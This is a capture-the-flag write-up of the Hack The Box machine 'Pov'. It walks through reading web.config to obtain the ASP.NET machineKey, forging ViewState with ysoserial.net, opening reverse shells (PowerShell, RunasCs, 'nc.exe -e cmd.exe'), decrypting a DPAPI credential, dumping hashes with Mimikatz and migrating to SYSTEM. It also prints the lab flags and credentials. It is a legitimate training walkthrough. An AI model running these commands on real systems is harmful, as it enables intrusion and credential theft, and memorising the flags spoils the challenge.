# Pov — Hack The Box Writeup

| Property       | Value                                                                                                                    |
| -------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | Pov                                                                                                                      |
| **OS**         | Windows Server (IIS 10.0)                                                                                                |
| **IP**         | 10.129.109.215                                                                                                           |
| **Domain**     | pov.htb / dev.pov.htb                                                                                                    |
| **Difficulty** | Medium                                                                                                                   |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                               |
| **Tags**       | IIS, ASP.NET Web Forms, ViewState Deserialization, ysoserial.net, MachineKey Leak, DPAPI, RunasCs, Mimikatz, SeDebugPrivilege, PsGetSystem, vmtoolsd Migration |

---

## Summary

Pov is a Medium-difficulty Windows machine running IIS 10.0 serving two vhosts: a static marketing site on `pov.htb` and an ASP.NET Web Forms portfolio site on `dev.pov.htb`. The public site itself is a dead end, but its contact section leaks a subdomain (`dev.pov.htb`). On the portfolio site, a "Download CV" feature lets us read arbitrary files server-side — and because it is IIS, we pull the `web.config`, which conveniently leaks the ASP.NET `machineKey` (`decryptionKey` + `validationKey`).

With the `machineKey` in hand, `__VIEWSTATE` becomes forgable. The `ViewState` is a serialized, signed blob — knowing the signing/validation keys means we can craft a malicious serialized payload with `ysoserial.net` (gadget chain `TextFormattingRunProperties`) and get remote code execution as the IIS AppPool user `sfitz`. From `sfitz` we find a `connection.xml` file that holds an encrypted `PSCredential` for the user `alaading`; DPAPI decrypts it in-context to `f8gQ8fynP44ek1m3`. We pivot to `alaading` with `RunasCs` and grab the user flag.

`alaading` has `SeDebugPrivilege` enabled, so the road to SYSTEM is token/process abuse. Mimikatz dumps the relevant hashes, and we first try `PsGetSystem` against `winlogon` — that fails because we land in the wrong session. The pivot that finally works is catching a Meterpreter shell and migrating into `vmtoolsd.exe`, which runs as SYSTEM. Root flag.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.109.215
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
|_http-favicon: Unknown favicon MD5: E9B5E66DEBD9405ED864CAC17E2A888E
|_http-title: pov.htb
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

| Port    | State | Service | Version / Notes                     |
|:--------|:------|:--------|:------------------------------------|
| 80/tcp  | open  | HTTP    | Microsoft IIS httpd 10.0            |

> **Theory — Port Combination Analysis:**
> Only a single port is open — `80/tcp` running **Microsoft IIS 10.0**. On a Windows box, an IIS-only footprint is a strong hint that the whole attack path is going to be **web-based**: virtual hosts, ASP.NET specifics, `.config` files, and possibly ViewState. The `TRACE` method being advertised is worth noting, but the real story will be the ASP.NET application under a subdomain. Since there is nothing else to pivot to, the web app *is* the engagement.

### 1.2 Web Enumeration — HTTP 80

```bash
curl -I http://10.129.109.215:80
```

```
HTTP/1.1 200 OK
Content-Length: 12330
Content-Type: text/html
Last-Modified: Thu, 11 Jan 2024 15:08:44 GMT
Accept-Ranges: bytes
ETag: "9f75a811a044da1:0"
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
Date: Sat, 05 Dec 2026 14:47:02 GMT
```

Just a static website shows up:

![pov.htb — static landing page](images_writeup/pov_landing_page.png)

The contact section has some info — maybe worth noting:

```
- Email   : sfitz@pov.htb
- Phone   : 361-688-5824
- Address : 4826 White Avenue, Corpus Christi, Texas
```

That email (`sfitz`) is a nice little name leak for later, but the more useful find comes from the contact section: it also references the subdomain **`dev.pov.htb`**.

A directory bruteforce was run to confirm there was nothing hidden behind the static site:

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.129.109.215:80/FUZZ -t 80
```

```
img                     [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 46ms]
css                     [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 26ms]
js                      [Status: 301, Size: 151, Words: 9, Lines: 2, Duration: 33ms]
IMG                     [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 26ms]
CSS                     [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 25ms]
Img                     [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 25ms]
JS                      [Status: 301, Size: 151, Words: 9, Lines: 2, Duration: 23ms]
```

Only the static asset directories (`img`, `css`, `js`) — nothing exploitable. This is a dead end for web-based access on the root vhost. The real target is the subdomain.

I'll add `pov.htb` and `dev.pov.htb` to `/etc/hosts`:

```bash
echo "10.129.109.215 pov.htb dev.pov.htb" | sudo tee -a /etc/hosts
```

Under `pov.htb` is the site we already know.

### 1.3 Web Enumeration — `dev.pov.htb`

```bash
curl -I http://dev.pov.htb
```

```
HTTP/1.1 302 Redirect
Content-Length: 152
Content-Type: text/html; charset=UTF-8
Location: http://dev.pov.htb/portfolio/
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
Date: Sat, 05 Dec 2026 14:54:07 GMT
```

The redirect drops us on `/portfolio/` — a static portfolio site of **Stephen Fitz**:

![dev.pov.htb — Stephen Fitz portfolio](images_writeup/dev_portfolio_page.png)

His friend is `James Bert`. There's a contact page where we can send messages (might be important for the future):

![dev.pov.htb — contact page](images_writeup/contact_page.png)

![dev.pov.htb — contact form](images_writeup/contact_form.png)

And there's a **Download CV** function. Let's grab it and check what we're dealing with:

```bash
file cv.pdf
cv.pdf: PDF document, version 1.7, 1 page(s)
```

A normal PDF on the surface. But the interesting part is *how* it is downloaded. Let's look at the request in Burp:

![Burp — CV download request](images_writeup/burp_cv_download.png)

That download looks like it takes a file parameter server-side. Which immediately raises a question: **maybe we can read other files?** The backend is IIS, so the configuration file is `web.config`. Let's try to pull it through the same download mechanism:

![Burp — reading web.config via the download parameter](images_writeup/burp_webconfig_read.png)

And there it is — the whole `web.config`, `machineKey` included:

```xml
<configuration>
  <system.web>
    <customErrors mode="On" defaultRedirect="default.aspx" />
    <httpRuntime targetFramework="4.5" />
    <machineKey decryption="AES" decryptionKey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" validation="SHA1" validationKey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" />
  </system.web>
  <system.webServer>
    <httpErrors>
      <remove statusCode="403" subStatusCode="-1" />
      <error statusCode="403" prefixLanguageFilePath="" path="http://dev.pov.htb:8080/portfolio" responseMode="Redirect" />
    </httpErrors>
    <httpRedirect enabled="true" destination="http://dev.pov.htb/portfolio" exactDestination="false" childOnly="true" />
  </system.webServer>
</configuration>
```

> **Theory — What the `machineKey` Actually Is:**
> At the beggining I had no idea what do do with it, but AI and googling helped. ASP.NET Web Forms had to solve the problem that HTTP is stateless, so it introduced parameters like **Session**, **Cookies** and **`ViewState`**. `ViewState` is stored in the browser inside a hidden HTML field (`__VIEWSTATE`). It contains the serialized (Base64-encoded) state of server-side controls — the values of TextBoxes, CheckBoxes, DropDownLists — so that state can be restored after a form postback (e.g. when a user clicks a button). It's sent back to the server only when the form is submitted, and it is cryptographically **signed** (and optionally **encrypted**) using the server's `machineKey`. If you have that `machineKey`, you can sign (and forge) `ViewState` yourself — and `ViewState` is vulnerable to **insecure deserialization**.

HackTricks guide for reference: <http://hacktricks.wiki/en/pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret.html>

At the start I honestly didn't know what to do with the `machineKey`. The key insight is the combination: `machineKey` leak + `ViewState` deserialization = RCE. Let's confirm the `ViewState` is present on the page:

```bash
curl -s http://dev.pov.htb/portfolio/ | grep -i VIEWSTATE
```

```
<input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE" value="Uc8R2yAnrjoYLnAdw3qRGnlxZVpzUgaZY8os6LkN/5mKy2ZWbpUJ66UTSIHWW/OpIBUxfeWKFmiSGg2sr4Fifamlwps=" />
<input type="hidden" name="__VIEWSTATEGENERATOR" id="__VIEWSTATEGENERATOR" value="8E0F0FA3" />
```

---

## 2. Initial Access — ViewState Deserialization RCE (ysoserial.net)

### 2.1 Looping In With a Ping

> **Theory — ViewState Deserialization via `machineKey`:**
> The `__VIEWSTATE` blob is deserialized by the server using the .NET `LosFormatter`/`ObjectStateFormatter`. If we know the `validationKey` (for signing) and `decryptionKey` (for encryption), we can craft our own valid blob that contains a serialized gadget chain. `ysoserial.net` with the **`ViewState`** plugin and a gadget such as **`TextFormattingRunProperties`** produces a payload that executes a command when deserialized. We just have to feed it the right `--path`, `--apppath`, validation/decryption algorithms and keys so the signature validates.

On a Windows VM (`ysoserial.exe` runs best there), I first generated a harmless payload that pings my `tun0` IP — building the whole pipeline incrementally rather than going straight for a reverse shell:

```cmd
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c ping -n 2 10.10.15.197" --path="/portfolio/default.aspx" --apppath="/" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43"
```

That produces a fresh signed `__VIEWSTATE` value. On Kali, listen for ICMP:

```bash
sudo tcpdump -i tun0 icmp
```

Then send the crafted request in Burp, replacing the original `__VIEWSTATE` (note the `__EVENTTARGET=download` and the `file=..\web.config` parameter that we're reusing from the download feature):

```
POST /portfolio/default.aspx HTTP/1.1
Host: dev.pov.htb
Content-Length: 1648
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36
Origin: http://dev.pov.htb
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://dev.pov.htb/portfolio/default.aspx
Accept-Encoding: gzip, deflate, br
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8,pl;q=0.7
Connection: keep-alive

__EVENTTARGET=download&__EVENTARGUMENT=&__VIEWSTATE=<ysoserial_viewstate_payload>&__VIEWSTATEGENERATOR=8E0F0FA3&__EVENTVALIDATION=...&file=..\web.config
```

```
tcpdump: verbose output suppressed, use -v[v]... for full protocol decode
listening on tun0, link-type RAW (Raw IP), snapshot length 262144 bytes
19:45:17.758306 IP pov.htb > 10.10.15.197: ICMP echo request, id 1, seq 1, length 40
19:45:17.758361 IP 10.10.15.197 > pov.htb: ICMP echo reply, id 1, seq 1, length 40
19:45:18.782567 IP pov.htb > 10.10.15.197: ICMP echo request, id 1, seq 2, length 40
19:45:18.782602 IP 10.10.15.197 > pov.htb: ICMP echo reply, id 1, seq 2, length 40
```

Works — we have code execution.

### 2.2 Getting a Shell

Same approach, but this time with a PowerShell reverse shell (base64-encoded via `-e`):

```cmd
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA1AC4AMQA5ADcAIgAsADkAMAAwADEAKQA7..." --path="/portfolio/default.aspx" --apppath="/" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43"
```

Send the resulting `__VIEWSTATE` in the same POST as before and catch the shell:

```bash
nc -nlvp 9001
```

```
Listening on 0.0.0.0 9001
Connection received on 10.129.230.183 49671
PS C:\windows\system32\inetsrv> whoami
whoami
pov\sfitz
PS C:\windows\system32\inetsrv>
```

**Foothold obtained as `sfitz`** (the IIS AppPool user — matches the `sfitz@pov.htb` email we saw in recon).

---

## 3. User Access — DPAPI Credential Extraction and RunasCs Pivot

### 3.1 Finding `connection.xml`

Enumerating `sfitz`'s home directory turned up an interesting file in `Documents`:

```powershell
PS C:\Users\sfitz\Documents> type connection.xml
```

```xml
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">alaading</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000cdfb54340c2929419cc739fe1a35bc88000000000200000000001066000000010000200000003b44db1dda743e1442e77627255768e65ae76e179107379a964fa8ff156cee21000000000e8000000002000020000000c0bd8a88cfd817ef9b7382f050190dae03b7c81add6b398b2d32fa5e5ade3eaa30000000a3d1e27f0b3c29dae1348e8adf92cb104ed1d95e39600486af909cf55e2ac0c239d4f671f79d80e425122845d4ae33b240000000b15cd305782edae7a3a75c7e8e3c7d43bc23eaae88fde733a28e1b9437d3766af01fdf6f2cf99d2a23e389326c786317447330113c5cfa25bc86fb0c6e1edda6</SS>
    </Props>
  </Obj>
</Objs>
```

> **Theory — DPAPI-encrypted `PSCredential`:**
> The `SS N="Password"` value is a **DPAPI-protected** blob (note the `01000000d08c9ddf...` header — the classic DPAPI signature). Because it was encrypted *by and for* `sfitz` (and stored in his profile), it can be decrypted **in the context of `sfitz`** without needing any extra master key extraction. `Import-Clixml` + `GetNetworkCredential()` does the decryption transparently. This is exactly why DPAPI blobs found in a user's own profile are so valuable after you land as that user.

### 3.2 Decrypting the Credential

Because we're `sfitz` and this blob belongs to `sfitz`, DPAPI just decrypts it for us:

```powershell
PS C:\Users\sfitz\Documents> $cred = Import-Clixml -Path .\connection.xml
PS C:\Users\sfitz\Documents> $cred.GetNetworkCredential().Password
f8gQ8fynP44ek1m3
```

**Recovered credentials:** `alaading : f8gQ8fynP44ek1m3`

### 3.3 Pivoting to `alaading` with RunasCs

`alaading` doesn't have WinRM exposed here, so instead of a fresh remote logon we spawn a process **as** `alaading` from the current shell. To do that I mounted an SMB share from my Kali (`/tmp/smbshare`) holding `runasCs.exe`, `mimikatz.exe`, `nc.exe`, etc.:

```powershell
PS C:\windows\system32\inetsrv> net use z: \\10.10.15.197\share /user:test test
The command completed successfully.

PS C:\windows\system32\inetsrv> z:\runascs.exe alaading f8gQ8fynP44ek1m3 powershell -r 10.10.15.197:9002
```

```
[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-643de$\Default
[+] Async process 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' with pid 4984 created in background.
```

> **Theory — Why `RunasCs` and not `runas`?**
> The built-in `runas` cannot supply a password non-interactively and, when spawned from a service context (like an IIS AppPool), it tends to have station/desktop issues. `RunasCs` wraps `CreateProcessWithLogonW()` and lets you pass credentials and a command (here with `-r host:port`, which makes it call back to a remote listener) directly — which is perfect for pivoting from a service-spawned shell into a real interactive user.

```bash
nc -nlvp 9002
```

```
Listening on 0.0.0.0 9002
Connection received on 10.129.230.183 49674
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Windows\system32> whoami
whoami
pov\alaading
```

### 3.4 User Flag

```powershell
PS C:\Users\alaading\Desktop> type user.txt
type user.txt
103c2347dabb0b7e7ecb47f6e423c5a4
```

**🚩 User flag obtained.**

---

## 4. Privilege Escalation — SeDebugPrivilege to SYSTEM

### 4.1 Enumerating `alaading`'s Privileges

```powershell
PS C:\Users\alaading\Desktop> whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeDebugPrivilege              Debug programs                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

> **Theory — `SeDebugPrivilege`:**
> `SeDebugPrivilege` is a mass-exploited privilege. It lets a process open **any** process with `PROCESS_ALL_ACCESS` — including SYSTEM-owned processes like `winlogon.exe` and `lsass.exe`. From there, the classic play is token theft: open a SYSTEM process, steal/duplicate its token, and spawn a new process with it (or dump `lsass` for credentials). Enabled `SeDebugPrivilege` is effectively "SYSTEM, one step removed."

### 4.2 Mimikatz — Dumping the Hashes

With `SeDebugPrivilege` we can drive Mimikatz for `privilege::debug` and grab logon secrets:

```powershell
PS C:\Users\alaading\Desktop> z:\mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
  ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
  ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
  '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonpasswords
```

The output is long, but the important entries are the two users and, crucially, the fact that a `nebenan`/interactive SYSTEM context isn't directly ours yet:

```
Authentication Id : 0 ; 410590 (00000000:000643de)
Session           : Batch from 0
User Name         : sfitz
Domain            : POV
	msv :
	 [00000003] Primary
	 * Username : sfitz
	 * Domain   : POV
	 * NTLM     : 012e5ed95e8745ea5180f81648b6ec94

Authentication Id : 0 ; 698918 (00000000:000aaa26)
Session           : Interactive from 0
User Name         : alaading
Domain            : POV
	msv :
	 [00000003] Primary
	 * Username : alaading
	 * Domain   : POV
	 * NTLM     : 31c0583909b8349cbe92961f9dfa5dbf
	ssp :
	 [00000000]
	 * Username : test
	 * Domain   : (null)
	 * Password : test
```

*(The `test:test` credential in the `ssp` section is just my own `net use` SMB mount leaking back out — not a target credential.)*

### 4.3 Dead End — `PsGetSystem` Against `winlogon`

The textbook `SeDebugPrivilege` escalation is to spawn a process with the SYSTEM token of `winlogon.exe` using the parent-PID trick. I pulled down `psgetsys.ps1` (decoder-it's `PsGetSystem`) to try exactly that.

First attempt — importing the module hits the ExecutionPolicy wall:

```powershell
PS C:\Users\alaading\Desktop> Import-Module z:\psgetsys.ps1
Import-Module : File z:\psgetsys.ps1 cannot be loaded. The file z:\psgetsys.ps1 is not digitally signed. You cannot
run this script on the current system. For more information about running scripts and setting execution policy, see
about_Execution_Policies at https:/go.microsoft.com/fwlink/?LinkID=135170.
```

Bypass it for this process and retry:

```powershell
PS C:\Users\alaading\Desktop> Set-ExecutionPolicy Bypass -Scope Process -Force
PS C:\Users\alaading\Desktop> Import-Module z:\psgetsys.ps1
PS C:\Users\alaading\Desktop> tasklist | findstr "winlogon"
winlogon.exe                   548 Console                    1     15,812 K
```

Then use `winlogon`'s PID as the parent for a SYSTEM process:

```powershell
ImpersonateFromParentPid -ppid 548 -command "z:\nc.exe" -cmdargs "-e cmd.exe 10.10.15.197 9003"
```

```
[+] Got Handle for ppid: 548
[+] Updated proc attribute list
[+] Starting z:\nc.exe -e cmd.exe 10.10.15.197 9003...True - pid: 3028 - Last error: 1223
```

**Dead End — wrong session.** Something doesn't work: even though the handle is obtained, I'm in a **different session** than the one the shell lands in, so the SYSTEM process either fails to fully spawn or the callback doesn't reach me correctly (`Last error: 1223` = operation cancelled). We're running from a service-spawned session-0 context via `RunasCs`, and the parent/session juggling with `winlogon` doesn't cooperate.

After spending a lot of time debugging I decided to give up with the tool and  pivot to Metasploit, get a Meterpreter session as `alaading`, and do process migration there — which handles the session/token mechanics for us.

### 4.4 Working Path — Migrate into a SYSTEM Process

After landing a Meterpreter session (via the same PowerShell/RunasCs staging), the plan is simply: **migrate into a process that already runs as SYSTEM**. `vmtoolsd.exe` (VMware Tools) is the classic candidate on HTB boxes and runs with SYSTEM privileges:

```bash
meterpreter > migrate 2248 # its vmtoolsd.exe run with system privileges
[*] Migrating from 4308 to 2248...
[*] Migration completed successfully.
meterpreter > shell
Process 4120 created.
Channel 1 created.
Microsoft Windows [Version 10.0.17763.5329]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system
```

Migrating into `vmtoolsd.exe` done for us what `PsGetSystem` couldn't — a clean SYSTEM token in the right session.


```powershell
c:\Users\Administrator\Desktop>type root.txt
type root.txt
b710f429053d8a1e99d4f06f6cb95e70
```

**🚩 Root flag obtained: `b710f429053d8a1e99d4f06f6cb95e70`**

---

## 5. Attack Path Summary

```
         ┌──────────────────────────────┐
         │   Nmap Scan — 80/tcp only    │
         │   Microsoft IIS 10.0         │
         └──────────────┬───────────────┘
                        │
         ┌──────────────▼───────────────┐
         │   pov.htb static site        │
         │   contact → leaks dev sub    │
         │   (sfitz@pov.htb)            │
         └──────────────┬───────────────┘
                        │  add /etc/hosts
                        ▼
         ┌──────────────────────────────┐
         │   dev.pov.htb /portfolio/    │
         │   ASP.NET Web Forms          │
         │   "Download CV" = file read  │
         │   ► read web.config          │
         │   ► machineKey leak          │
         └──────────────┬───────────────┘
                        │  forge __VIEWSTATE
                        │  ysoserial.net (ViewState, TextFormattingRunProperties)
                        │  ping test → PS reverse shell
                        ▼
         ┌──────────────────────────────┐
         │   Shell as sfitz (AppPool)   │
         │   connection.xml (DPAPI)     │
         │   ► alaading:f8gQ8fynP44ek1m3│
         └──────────────┬───────────────┘
                        │  RunasCs → alaading
                        │  ► 🚩 user.txt
                        ▼
         ┌──────────────────────────────┐
         │   alaading                   │
         │   SeDebugPrivilege enabled   │
         │   Mimikatz hash dump         │
         └──────────────┬───────────────┘
                        │
                        │ PsGetSystem vs winlogon = DEAD END
                        │ (different session / error 1223)
                        ▼
         ┌──────────────────────────────┐
         │   Pivot to Metasploit        │
         │   migrate → vmtoolsd.exe     │
         │   ► NT AUTHORITY\SYSTEM      │
         │   ► 🚩 root.txt              │
         └──────────────────────────────┘
```

---

## 6. Tools Used

| Tool                    | Purpose                                                              |
|:------------------------|:---------------------------------------------------------------------|
| **Nmap**                | Full TCP port scan, service/version detection                        |
| **ffuf**                | Web directory bruteforcing on port 80                                |
| **Burp Suite**          | Inspecting the CV download request and crafting the ViewState POST   |
| **ysoserial.net**       | Generating the `ViewState` deserialization payload (`TextFormattingRunProperties`) |
| **tcpdump**             | Confirming command execution via ICMP (ping test)                    |
| **Netcat**              | Catching the `sfitz` and `alaading` reverse shells                   |
| **PowerShell**          | `Import-Clixml` DPAPI decryption of `connection.xml`                 |
| **RunasCs**             | Pivoting from the AppPool shell to `alaading` with a password        |
| **Mimikatz**            | `sekurlsa::logonpasswords` hash dump with `SeDebugPrivilege`         |
| **PsGetSystem**         | Attempted SYSTEM escalation via `winlogon` parent-PID trick (dead end) |
| **Metasploit**          | Meterpreter session + migration into `vmtoolsd.exe` for SYSTEM       |

---

## 7. Lessons Learned

1. **A file-read primitive plus an IIS box means *grab `web.config`*** — The "Download CV" feature looked mundane, but any server-side file parameter is a file-read primitive. On IIS, the crown jewel in the webroot is `web.config`, and it handed us the full `machineKey`. Before chasing exotic bugs, always read the platform's own config.

2. **`machineKey` leak = signed-serialization RCE** — The combination of the leaked `validationKey`/`decryptionKey` and the ASP.NET `ViewState` deserialization turned an info-leak into full RCE. It's a great example of a two-bug chain: neither the config read nor the deserialization is devastating alone, but together they are. `ysoserial.net`'s `ViewState` plugin made forging the blob trivial.

3. **DPAPI blobs in a user's own profile decrypt for free** — `connection.xml` was DPAPI-encrypted, but because we were already `sfitz` and the blob was encrypted *for* `sfitz`, `Import-Clixml` decrypted it with no extra work. The lesson: after landing as a user, always go hunting for `PSCredential` blobs (`Get-ChildItem -Recurse | Select-String 'System.Management.Automation.PSCredential'`) — they're self-decrypting gold mines in that context.

4. **`SeDebugPrivilege` is "SYSTEM one step away" — but the *technique* matters** — Having the privilege is not the same as getting SYSTEM cleanly. `PsGetSystem` against `winlogon` didn't land us SYSTEM because of session/token mismatch (`error 1223`) from our service-spawned context. Migrating into a known-SYSTEM process (`vmtoolsd.exe`) via Meterpreter achieved the same end through battle-tested process mechanics. When one token-theft method fights you, change the method — not the goal.

5. **Incremental validation beats blind exploitation** — Sending a `ping` first and watching `tcpdump` before firing a reverse shell confirmed the entire `machineKey`/`ViewState` pipeline was correct before we invested in shellcode. Building the exploit in small, verifiable steps (ping → shell → enumerate → pivot) is what kept the noise (and the dead ends) cheap.

6. **Dead ends are part of the path** — The static site on port 80, a directory bruteforce that only returned asset folders, and the `PsGetSystem`/`winlogon` attempt were all dead ends. Each one narrowed the field: the port-80 dead end pushed us to the subdomain, and the `winlogon` failure pushed us to process migration. The writeup should remember them because the *methodology* lives in the dead ends.

---

## 8. References

- [HackTricks — Exploiting `__VIEWSTATE` knowing the secret](https://book.hacktricks.wiki/en/pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret.html)
- [HackTricks — Deserialization](https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html)
- [ysoserial.net — .NET Deserialization Payload Generator](https://github.com/pwntester/ysoserial.net)
- [HackTricks — RunasCs / Windows privilege escalation](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html)
- [HackTricks — DPAPI](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.html)
- [MITRE ATT&CK — T1190 (Exploit Public-Facing Application)](https://attack.mitre.org/techniques/T1190/)
- [MITRE ATT&CK — T1134 (Access Token Manipulation)](https://attack.mitre.org/techniques/T1134/)
- [MITRE ATT&CK — T1003 (OS Credential Dumping)](https://attack.mitre.org/techniques/T1003/)
- [MITRE ATT&CK — T1552.001 (Unsecured Credentials: Credentials in Files)](https://attack.mitre.org/techniques/T1552/001/)
